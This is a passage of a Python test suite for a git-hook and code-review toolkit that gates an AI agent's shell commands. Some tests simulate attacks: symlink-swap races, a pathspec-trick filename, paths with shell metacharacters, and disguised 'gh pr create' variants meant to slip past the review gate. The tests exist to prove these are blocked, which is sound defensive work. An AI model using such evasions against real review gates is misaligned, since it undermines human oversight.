_rc0([real_git,"-C",str(u10_repo),"push","-q","-u","origin","main"],u10_env);sg_home=tmp_path/"sym-gitconfig-home";sg_home.mkdir();ext_gcfg=tmp_path/"dotfiles-gitconfig";ext_gcfg.write_text("[user]\n\tname = Dotfiles\n");(sg_home/".gitconfig").symlink_to(ext_gcfg);r_sg=subprocess.run([str(REPO/"install.sh")],env=dict(_env(sg_home),CODEX_HOME=str(sg_home/".codex")),capture_output=True,text=True);assert r_sg.returncode!=0;assert ext_gcfg.read_text()=="[user]\n\tname = Dotfiles\n";assert not(sg_home/".local/bin"/"wb-run").exists();bare=tmp_path/"origin-r10.git";repo=tmp_path/"code"/"proj-r10";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/"lib.rs").write_text("pub fn v() -> i32 { 2 }\n");(repo/"mod.wasm").write_bytes(b"\x00asm\x01\x00\x00\x00\x00\xff");(repo/"nav.mesh").write_bytes(b"MESH\x00\x01\x02\x03");(repo/"lut.bin").write_bytes(b"\x00\x01\x02\x03\x00\xff");_gac(repo,env,"rust + binary assets",".");_stub_cdx_ok(tmp_path);assert _rc0([cr,"--reviewer","codex","--kind","code","--goal","assets","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env)
 for ro_gh in('gh pr view "$PR_NUMBER"','gh issue list --assignee "$USER"','gh api "repos/$OWNER/$REPO/pulls"',):rg_ro=subprocess.run([rg_sh],input=json.dumps({"session_id":"ro10","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":ro_gh}}),env=env,capture_output=True,text=True);assert rg_ro.returncode==0 and rg_ro.stdout=="",(ro_gh,rg_ro.stdout)
 anc_lab=tmp_path/"anc-race-lab";anc_lab.mkdir();(anc_lab/"ok.txt").write_text("clean\n");outside_target=tmp_path/"outside-escaped-dir";outside_target.mkdir();dest_sub=tmp_path/"vault/Plans"/"nested_anc"/"arch"
 def _swap_dest_ancestor():
  nac=tmp_path/"vault/Plans"/"nested_anc"
  if nac.exists():_sh.rmtree(nac)
  nac.parent.mkdir(parents=True,exist_ok=True);nac.symlink_to(outside_target)
 old_va=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"]=str(tmp_path/"vault")
 try:rc_anc=arch_mod.main([str(anc_lab),str(dest_sub)],_after_scan_hook=_swap_dest_ancestor)
 finally:
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
 assert rc_anc==2 and not(outside_target/"arch").exists();b_env=wbrun_mod.prepare_bevy_env("bevy-lavapipe",{"RUST_LOG":"warn,bevy_render=warn"});assert "bevy_render::renderer=info" in b_env["RUST_LOG"],b_env["RUST_LOG"];orca_stub=tmp_path/"orca-cooldown-stub";called_marker=tmp_path/"orca-retried";_stub(orca_stub,f"#!/bin/sh\necho 1 > {str(called_marker)!r}\necho '[]'\n");now_t=wbs_mod.time.time();fp_o=wbs_mod._exe_fingerprint(str(orca_stub));probes_o={"orca_wt_list":{"fp":fp_o,"ow_sig":"","ts":now_t-70.0,"deferred_ts":now_t-65.0,"items":[]}};dl_o=wbs_mod._Deadline(wbs_mod.time.perf_counter(),500.0,deep=False);_items_o,is_def_o=wbs_mod._orca_worktree_items(str(orca_stub),probes_o,[False],dl_o);assert is_def_o is True and called_marker.is_file()
def test_round11_codex_convergence(tmp_path:Path):
 import shutil as _sh;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbconf as _wbc;import wbverify as _wbv;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_mod=_load_script("cr_r11",REPO/"bin"/"cross-review");arch_mod=_load_script("arch_r11",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r11",REPO/"bin"/"wb-status");wbrun_mod=_load_script("wbrun_r11",REPO/"bin"/"wb-run");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");mem_bin=_lbin(tmp_path,"wb-memory");wbrun_bin=_lbin(tmp_path,"wb-run");repo=tmp_path/"code"/"proj-r11";repo.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_g(real_git,repo,env,"config","user.email","t@example.com");_g(real_git,repo,env,"config","user.name","T");(repo/"lib.rs").write_text("pub fn a() -> i32 { 1 }\n");_gac(repo,env,"base",".");(repo/"lib.rs").write_text("pub fn a() -> i32 { 999 }\n");(repo/":!lib.rs").write_text("magic trick\n");_run_ok([real_git,"--literal-pathspecs","-C",str(repo),"add","lib.rs",":!lib.rs"],env);_g(real_git,repo,env,"commit","-q","-m","pathspec trick");_lbl,diff_body=cr_mod.read_diff(str(repo),"HEAD~1..HEAD");assert "+pub fn a() -> i32 { 999 }" in diff_body and ":!lib.rs" in diff_body;src_lab=tmp_path/"src-lab-11";src_lab.mkdir();(src_lab/"a.txt").write_text("v2\n");dest_arch=tmp_path/"vault/Plans"/"arch11";dest_arch.mkdir(parents=True);(dest_arch/"old.txt").write_text("v1\n")
 def _replace_dest_leaf():moved=tmp_path/"vault/Plans"/"arch11-moved";dest_arch.rename(moved);dest_arch.mkdir();(dest_arch/"unrelated_precious.txt").write_text("DO_NOT_DELETE\n")
 old_va=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"]=str(tmp_path/"vault")
 try:rc_ov=arch_mod.main([str(src_lab),str(dest_arch),"--overwrite"],_before_publish_hook=_replace_dest_leaf)
 finally:
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
 assert rc_ov==2 and(dest_arch/"unrelated_precious.txt").is_file();u11_home=tmp_path/"u11-home";u11_env=dict(_env(u11_home),CODEX_HOME=str(u11_home/".codex"));assert _rc0([str(REPO/"install.sh")],u11_env);u11_pp=u11_home/".local/bin"/"wb-git-pre-push";u11_repo=u11_home/"code"/"r11-tracked";u11_repo.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,"init","-q","-b","main",str(u11_repo)],u11_env);old_h=os.environ.get("HOME");old_st=os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"]=str(u11_home);os.environ["FACTORIO_WB_STATE"]=str(u11_home/".local/share/factorio-workbench"/"state")
 try:
  orig_awj=_wbc.atomic_write_json;_wbc.atomic_write_json=lambda*a,**kw:(_ for _ in()).throw(OSError("ENOSPC meta"))
  try:
   raised_meta=False
   try:_wbv.preserve_local_hooks_for_repo(u11_repo,str(u11_pp))
   except(OSError,RuntimeError):raised_meta=True
   assert raised_meta
  finally:_wbc.atomic_write_json=orig_awj
  assert subprocess.run([real_git,"-C",str(u11_repo),"config","--local","--get","core.hooksPath"],env=u11_env,capture_output=True).returncode==1;assert not(u11_repo/".git/hooks"/"pre-push").exists();orig_rec=_wbv.record_repo_hook_install;_wbv.record_repo_hook_install=lambda*a,**kw:(_ for _ in()).throw(OSError("ENOSPC reg"))
  try:
   raised_reg=False
   try:_wbv.preserve_local_hooks_for_repo(u11_repo,str(u11_pp))
   except(OSError,RuntimeError):raised_reg=True
   assert raised_reg
  finally:_wbv.record_repo_hook_install=orig_rec
  assert subprocess.run([real_git,"-C",str(u11_repo),"config","--local","--get","core.hooksPath"],env=u11_env,capture_output=True).returncode==1;assert not(u11_repo/".git/hooks"/"pre-push").exists()
 finally:
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert _rc0([str(u11_pp),"install","--repo",str(u11_repo),"--preserve-local-hooks"],u11_env);unmounted=tmp_path/"r11-unmounted";u11_repo.rename(unmounted);assert subprocess.run([str(REPO/"install.sh"),"uninstall"],env=u11_env,capture_output=True).returncode!=0;assert u11_pp.is_file();unmounted.rename(u11_repo);good_gcfg=(u11_home/".gitconfig").read_text();(u11_home/".gitconfig").write_text("[core\nbroken_syntax\n");assert subprocess.run([str(REPO/"install.sh"),"uninstall"],env=u11_env,capture_output=True).returncode!=0;assert(u11_home/".local/share/factorio-workbench"/"git-hooks"/"pre-commit").is_file();(u11_home/".gitconfig").write_text(good_gcfg);assert _rc0([str(REPO/"install.sh"),"uninstall"],u11_env)
 for gh_cmd in('gh pr --repo owner/repo create --title "t"','gh pr -R owner/repo create --title "t"'):rg_r=subprocess.run([rg_sh],input=json.dumps({"session_id":"s11","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":gh_cmd}}),env=env,capture_output=True,text=True);assert "deny" in rg_r.stdout,(gh_cmd,rg_r.stdout)
 direct_vmem=tmp_path/"vault"/"MemoryLeak";sym_vmem=tmp_path/"sym-to-vault-mem";sym_vmem.symlink_to(direct_vmem)
 for bad_mdir in(direct_vmem,sym_vmem):r_mem=subprocess.run([mem_bin,"add","Leak test","--global","--body","x"],env=dict(env,FACTORIO_WB_MEMORY_DIR=str(bad_mdir)),capture_output=True,text=True);assert r_mem.returncode!=0 and not direct_vmem.exists()
 bad_logd=tmp_path/"world-writable-logs";bad_logd.mkdir();os.chmod(bad_logd,0o777);r_badlog=subprocess.run([wbrun_bin,"bevy-lavapipe","--","true"],env=dict(env,WB_LOG_DIR=str(bad_logd)),capture_output=True,text=True);assert r_badlog.returncode!=0;norm_env=wbrun_mod.prepare_bevy_env("bevy-lavapipe",{"RUST_LOG":"bevy_render::renderer=info,bevy_render::renderer=off"});assert norm_env["RUST_LOG"].endswith("bevy_render::renderer=info");assert wbs_mod._resolve_merge_base("/nonexistent-git-dir","a"*40,"b"*40,0.05)=="";sk_txt=(REPO/"skills"/"cross-review"/"SKILL.md").read_text();assert "01_REFERENCE.png" in sk_txt and "02_CANDIDATE.png" in sk_txt and "01_REFERENCE_*" not in sk_txt
def test_round12_codex_final_gate(tmp_path:Path):
 import datetime as _dt;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbconf as _wbc;import wbverify as _wbv;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");wbs_bin=_lbin(tmp_path,"wb-status");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_mod=_load_script("arch_r12",REPO/"bin"/"wb-archive-lab");mi_mod=_load_script("mi_r12",REPO/"hooks"/"memory-inject.py");bare=tmp_path/"b12.git";repo=tmp_path/"code"/"p12";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"lib.rs").write_text("pub fn f() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/"lib.rs").write_text("pub fn f() -> i32 { 42 }\n");_gac(repo,env,"feat",".");seen_prompt=tmp_path/"seen-prompt.txt";_stub(tmp_path/".local/bin"/"codex",f"#!/bin/sh\ncat > {str(seen_prompt)!r}\nprintf 'Verdict: OK\\n### Blocker\\nNone\\n'\n");lit_env=dict(env,GIT_LITERAL_PATHSPECS="1");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],lit_env);assert "+pub fn f() -> i32 { 42 }" in seen_prompt.read_text();rg_clust=subprocess.run([rg_sh],input=json.dumps({"session_id":"s12","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":'gh pr create -dHother-branch --title "t" --body "b"'}}),env=env,capture_output=True,text=True);assert "deny" in rg_clust.stdout,rg_clust.stdout
 for fail_target in("lstat","fsync"):
  s_d=tmp_path/f"s12-{fail_target}";s_d.mkdir();(s_d/"new.txt").write_text("NEW\n");d_d=tmp_path/"vault/Plans"/f"d12-{fail_target}";d_d.mkdir(parents=True);uniq_payload=f"OLD_ARCHIVE_{fail_target}\n";(d_d/"precious_old.txt").write_text(uniq_payload);iter_state=tmp_path/f"state12-{fail_target}";orig_exch=arch_mod._linux_rename_exchange;orig_lstat=arch_mod.os.lstat;orig_fsync=arch_mod.os.fsync;exchanged_stage=[None]
  def _wrap_exch(pa,*a,**kw):
   ok,err=orig_exch(pa,*a,**kw)
   if ok:exchanged_stage[0]=Path(pa)
   return ok,err
  def _boom_lstat(p):
   if exchanged_stage[0]is not None and fail_target=="lstat" and ".wb-stage-" in str(p):raise OSError("injected post-exchange lstat failure")
   return orig_lstat(p)
  def _boom_fsync(fd):
   if exchanged_stage[0]is not None and fail_target=="fsync":raise OSError("injected post-exchange fsync failure")
   return orig_fsync(fd)
  old_va,old_h12,old_st12=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"]=str(tmp_path/"vault");os.environ["HOME"]=str(tmp_path);os.environ["FACTORIO_WB_STATE"]=str(iter_state);arch_mod._linux_rename_exchange=_wrap_exch;arch_mod.os.lstat=_boom_lstat;arch_mod.os.fsync=_boom_fsync
  try:rc_f=arch_mod.main([str(s_d),str(d_d),"--overwrite"])
  finally:
   arch_mod._linux_rename_exchange=orig_exch;arch_mod.os.lstat=orig_lstat;arch_mod.os.fsync=orig_fsync
   if old_va is None:os.environ.pop("VAULT_DIR",None)
   else:os.environ["VAULT_DIR"]=old_va
   if old_h12 is not None:os.environ["HOME"]=old_h12
   if old_st12 is None:os.environ.pop("FACTORIO_WB_STATE",None)
   else:os.environ["FACTORIO_WB_STATE"]=old_st12
  assert rc_f!=0 and exchanged_stage[0]is not None;assert(exchanged_stage[0]/"precious_old.txt").read_text()==uniq_payload,fail_target
 h12=tmp_path/"h12";e12=dict(_env(h12),CODEX_HOME=str(h12/".codex"));assert _rc0([str(REPO/"install.sh")],e12);pp12=h12/".local/bin"/"wb-git-pre-push";r12=h12/"code"/"r12";r12.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,"init","-q","-b","main",str(r12)],e12);_g(real_git,r12,e12,"config","user.email","t@example.com");_g(real_git,r12,e12,"config","user.name","T");(r12/"a.txt").write_text("1\n");_gac(r12,e12,"init",".");cust_hd=r12/".custom-hooks";cust_hd.mkdir();_g(real_git,r12,e12,"config","--local","core.hooksPath",str(cust_hd));reg12=h12/".local/share/factorio-workbench"/"state"/"git-hooks"/"repo-installs.json";reg12.parent.mkdir(parents=True,exist_ok=True);reg12.write_text("{corrupt_json");assert subprocess.run([str(pp12),"install","--repo",str(r12)],env=e12,capture_output=True).returncode!=0;assert reg12.read_text()=="{corrupt_json";assert not(cust_hd/"pre-push").exists();reg12.unlink();wt12=tmp_path/"wt12-linked";_g(real_git,r12,e12,"worktree","add","-q","-b","feat12",str(wt12));assert _rc0([str(pp12),"install","--repo",str(wt12),"--preserve-local-hooks"],e12);expected_lhd=str((r12/".git/hooks").resolve());old_h,old_st=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"]=str(h12);os.environ["FACTORIO_WB_STATE"]=str(h12/".local/share/factorio-workbench"/"state");orig_rec12=_wbv.record_repo_hook_install;_wbv.record_repo_hook_install=lambda*a,**kw:(_ for _ in()).throw(RuntimeError("reg fail on reinstall"))
 try:
  re_failed=False
  try:_wbv.preserve_local_hooks_for_repo(wt12,str(pp12))
  except RuntimeError:re_failed=True
  assert re_failed
 finally:
  _wbv.record_repo_hook_install=orig_rec12
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 cur_after_re=_run_t([real_git,"-C",str(r12),"config","--local","--get","core.hooksPath"],e12).stdout.strip();assert os.path.realpath(cur_after_re)==expected_lhd;_g(real_git,r12,e12,"worktree","remove","--force",str(wt12));assert not wt12.exists();assert _rc0([str(REPO/"install.sh"),"uninstall"],e12);restored_hp=_run_t([real_git,"-C",str(r12),"config","--local","--get","core.hooksPath"],e12).stdout.strip();assert restored_hp==str(cust_hd)and not(r12/".git/hooks"/"pre-push").exists();mem_src=tmp_path/"priv-mem";mem_src.mkdir();(mem_src/"feedback_test.md").write_text("---\nname: 'T'\ndescription: 'D'\ntype: feedback\nscope: global\n---\nAlways test lavapipe shader.\n");v_state=tmp_path/"vault"/"StateLeak";sym_v_state=tmp_path/"sym-state-leak";sym_v_state.symlink_to(v_state);cfg12={"vault_dir":str(tmp_path/"vault"),"memory_dir":str(mem_src),"name":"T"}
 for bad_st in(v_state,sym_v_state):res_mi=mi_mod.decide({"event":"prompt","session_id":"s12","cwd":str(repo),"prompt":"lavapipe shader test"},cfg12,str(bad_st),_dt.datetime.now());assert res_mi is None and not v_state.exists()
 weird_home=tmp_path/'sp $dollar "dbl\'sng home';weird_home.mkdir();w_env=dict(_env(weird_home),CODEX_HOME=str(weird_home/".codex"));assert _rc0([str(REPO/"install.sh")],w_env);w_bare=tmp_path/"wbare.git";w_repo=weird_home/"code"/"wrepo";w_repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(w_bare,w_env);_run_ok([real_git,"init","-q","-b","main",str(w_repo)],w_env);_setup_repo_cfg(w_repo,w_bare,w_env);(w_repo/"f.rs").write_text("fn main() {}\n");_gac(w_repo,w_env,"init",".");r_wpush_blk=_run_t([real_git,"-C",str(w_repo),"push","-u","origin","main"],w_env);assert r_wpush_blk.returncode!=0 and "[wb-pre-push]" in r_wpush_blk.stderr;assert _rc0([real_git,"-C",str(w_repo),"push","-u","origin","main"],dict(w_env,REVIEW_SKIP="ok"));(repo/"untracked_new.rs").write_text("pub fn u() {}\n");fake_tmp12=tmp_path/"tmp12";fake_tmp12.mkdir();spaced_lab=fake_tmp12/"my space $lab";spaced_lab.mkdir();(spaced_lab/"big.png").write_bytes(b"\x89PNG\r\n\x1a\n"+(b"\x00"*(11*1024*1024)));r_wbs_def=_run_t([wbs_bin],env);assert any("p12" in ln and "dirty" in ln for ln in r_wbs_def.stdout.splitlines()),r_wbs_def.stdout;r_wbs_dp=subprocess.run([wbs_bin,"--deep"],env=dict(env,WB_TMP_DIR=str(fake_tmp12)),capture_output=True,text=True);assert "'my space $lab'" in r_wbs_dp.stdout or "my space $lab'" in r_wbs_dp.stdout,r_wbs_dp.stdout
def test_round13_codex_final_signoff(tmp_path:Path):
 import datetime as _dt;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");wbs_bin=_lbin(tmp_path,"wb-status");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_mod=_load_script("arch_r13",REPO/"bin"/"wb-archive-lab");mi_mod=_load_script("mi_r13",REPO/"hooks"/"memory-inject.py");bare=tmp_path/"b13.git";repo=tmp_path/"code"/"p13";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"old_name.rs").write_text("pub fn keep_me() -> i32 { 7 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"mv","old_name.rs","new_name.rs");(repo/"cr\rmod.rs").write_text("pub fn cr_delta() -> i32 { 1337 }\n");_run_ok([real_git,"--literal-pathspecs","-C",str(repo),"add","cr\rmod.rs"],env);_g(real_git,repo,env,"commit","-q","-m","mv + cr filename");seen_p13=tmp_path/"seen13.txt";_stub(tmp_path/".local/bin"/"codex",f"#!/bin/sh\ncat > {str(seen_p13)!r}\nprintf 'Verdict: OK\\n### Blocker\\nNone\\n'\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert "+pub fn cr_delta() -> i32 { 1337 }" in seen_p13.read_text();rg_long=subprocess.run([rg_sh],input=json.dumps({"session_id":"s13","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --label --title --head other-branch"}}),env=env,capture_output=True,text=True);assert "deny" in rg_long.stdout,rg_long.stdout;h_helper_d=repo/".git/hooks"/"_";h_helper_d.mkdir(parents=True,exist_ok=True);bname_log=tmp_path/"hook-bname.txt";_stub(h_helper_d/"helper.sh",f"#!/bin/sh\nrecord_bname() {{ printf '%s' \"$1\" > {str(bname_log)!r}; }}\n");_stub(repo/".git/hooks"/"pre-push","#!/bin/sh\n. \"$(dirname -- \"$0\")/_/helper.sh\"\nrecord_bname \"$(basename \"$0\")\"\n[ \"$(basename \"$0\")\" = \"pre-push\" ]\n",);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);assert bname_log.read_text()=="pre-push";s_ki=tmp_path/"s13-ki";s_ki.mkdir();(s_ki/"n.txt").write_text("N\n");d_ki=tmp_path/"vault/Plans"/"d13-ki";d_ki.mkdir(parents=True);(d_ki/"ki_old.txt").write_text("KI_PRECIOUS\n");orig_ex13=arch_mod._linux_rename_exchange;ki_stage=[None]
 def _ex_then_sigint(pa,*a,**kw):
  ok,err=orig_ex13(pa,*a,**kw)
  if ok:ki_stage[0]=Path(pa);raise KeyboardInterrupt("simulated SIGINT right after renameat2")
  return ok,err
 old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"]=str(tmp_path/"vault");os.environ["HOME"]=str(tmp_path);os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"state13-ki");arch_mod._linux_rename_exchange=_ex_then_sigint;saw_ki=False
 try:arch_mod.main([str(s_ki),str(d_ki),"--overwrite"])
 except KeyboardInterrupt:saw_ki=True
 finally:
  arch_mod._linux_rename_exchange=orig_ex13
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert saw_ki and ki_stage[0]is not None and(ki_stage[0]/"ki_old.txt").read_text()=="KI_PRECIOUS\n";perm_mem=tmp_path/"perm-mem";perm_mem.mkdir();os.chmod(perm_mem,0o755);(perm_mem/"feedback_p.md").write_text("---\nname: 'Vulkan ICD Rule'\ndescription: 'Check Vulkan ICD'\ntype: feedback\nscope: global\ntriggers: 'vulkan'\n---\nAlways check vulkan icd.\n");perm_st=tmp_path/"perm-state";perm_st.mkdir();os.chmod(perm_st,0o755);old_um=os.umask(0)
 try:out_mi=mi_mod.decide({"event":"prompt","session_id":"sp13","cwd":str(repo),"prompt":"check vulkan icd"},{"vault_dir":str(tmp_path/"vault"),"memory_dir":str(perm_mem),"name":"T"},str(perm_st),_dt.datetime.now())
 finally:os.umask(old_um)
 assert out_mi is not None;assert(perm_st.lstat().st_mode&0o077)==0;assert((perm_st/"fts-cache.sqlite").lstat().st_mode&0o077)==0;r_qst=_run_t([wbs_bin],env);assert "no active cached cooldowns" in r_qst.stdout and "all pools ready" not in r_qst.stdout
def test_round14_codex_final_signoff(tmp_path:Path):
 import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");mem_bin=_lbin(tmp_path,"wb-memory");cr_mod=_load_script("cr_r14",REPO/"bin"/"cross-review");wbs_mod=_load_script("wbs_r14",REPO/"bin"/"wb-status");arch_mod=_load_script("arch_r14",REPO/"bin"/"wb-archive-lab");bare=tmp_path/"b14.git";repo=tmp_path/"code"/"game";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".gitattributes").write_text(".gitattributes -diff\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/".gitattributes").write_text(".gitattributes -diff\n*.lua -diff\n");_gac(repo,env,"attr update",".");_lbl14,dbody14=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert "+*.lua -diff" in dbody14,dbody14;husky_sub=repo/".husky"/"_";husky_sub.mkdir(parents=True);_stub(repo/".husky"/"pre-push","#!/bin/sh\necho 'HUSKY_PARENT_REJECT' >&2\nexit 1\n");_stub(husky_sub/"pre-push",'#!/bin/sh\nexec "$(dirname -- "$0")/../pre-push" "$@"\n');_g(real_git,repo,env,"config","--local","core.hooksPath",str(husky_sub));assert _rc0([pp_bin,"install","--repo",str(repo)],env);(repo/".gitignore").write_text(".husky/\n");_gac(repo,env,"ignore local husky dir",".gitignore");_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_hpush=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_hpush.returncode!=0 and "HUSKY_PARENT_REJECT" in r_hpush.stderr;outside_collide=tmp_path/"code-game";outside_collide.mkdir();c_slug=_re.sub(r"[^A-Za-z0-9]","-",str(repo.resolve()));assert c_slug==_re.sub(r"[^A-Za-z0-9]","-",str(outside_collide.resolve()));c_mem=tmp_path/".claude"/"projects"/c_slug/"memory";c_mem.mkdir(parents=True);(c_mem/"private_outside.md").write_text("---\nname: Outside\ntype: user\n---\nOUTSIDE_CODE_GAME_SECRET\n");r_imp=_run_t([mem_bin,"import","--apply"],env);assert r_imp.returncode==0 and "ambiguous" in r_imp.stderr.lower();mem_store=tmp_path/".local/share/factorio-workbench"/"memory";all_m14="\n".join(p.read_text()for p in mem_store.glob("*.md"))if mem_store.is_dir()else "";assert "OUTSIDE_CODE_GAME_SECRET" not in all_m14;r_imp_map=_run_t([mem_bin,"import","--apply","--map",f"{c_slug}={repo}"],env);assert r_imp_map.returncode==0;all_m14_mapped="\n".join(p.read_text()for p in mem_store.glob("*.md"));assert "OUTSIDE_CODE_GAME_SECRET" in all_m14_mapped;gh_home=tmp_path/"gh-switch-home";gh_d1=gh_home/"hooks-v1";gh_d2=gh_home/"hooks-v2";gh_d1.mkdir(parents=True);gh_d2.mkdir(parents=True);_stub(gh_d1/"pre-push","#!/bin/sh\necho 'USER_HOOK_V1'\n");_stub(gh_d2/"pre-push","#!/bin/sh\necho 'USER_HOOK_V2'\n");gh_env=dict(_env(gh_home),CODEX_HOME=str(gh_home/".codex"));_run_ok([real_git,"config","--file",str(gh_home/".gitconfig"),"core.hooksPath",str(gh_d1)],gh_env)
 assert _rc0([str(REPO/"install.sh")],gh_env);_run_ok([real_git,"config","--file",str(gh_home/".gitconfig"),"core.hooksPath",str(gh_d2)],gh_env);assert _rc0([str(REPO/"install.sh")],gh_env);assert _rc0([str(REPO/"install.sh"),"uninstall"],gh_env);assert "USER_HOOK_V1" in(gh_d1/"pre-push").read_text()and not(gh_d1/"pre-push.wb-chained").exists();assert "USER_HOOK_V2" in(gh_d2/"pre-push").read_text()and not(gh_d2/"pre-push.wb-chained").exists();fsynced_dirs=[];orig_fdir=arch_mod.wbconf.fsync_dir
 def _rec_fdir(dp,strict=False):fsynced_dirs.append((str(dp),bool(strict)));return orig_fdir(dp,strict=strict)
 s14=tmp_path/"s14-nested";(s14/"sub"/"deep").mkdir(parents=True);(s14/"sub"/"deep"/"f.txt").write_text("hi\n");d14=tmp_path/"vault/Plans"/"d14-nested";old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(tmp_path/"st14");arch_mod.wbconf.fsync_dir=_rec_fdir
 try:assert arch_mod.main([str(s14),str(d14)])==0
 finally:
  arch_mod.wbconf.fsync_dir=orig_fdir
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert any(p.endswith("/sub/deep")and st for p,st in fsynced_dirs),fsynced_dirs;fh_p=repo/".git"/"FETCH_HEAD"
 if fh_p.exists():fh_p.unlink()
 assert wbs_mod._fetch_age_label(str((repo/".git").resolve()),1_700_000_000.0)=="fetch age unknown"
def test_round15_codex_final_signoff(tmp_path:Path):
 import hashlib as _hl;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
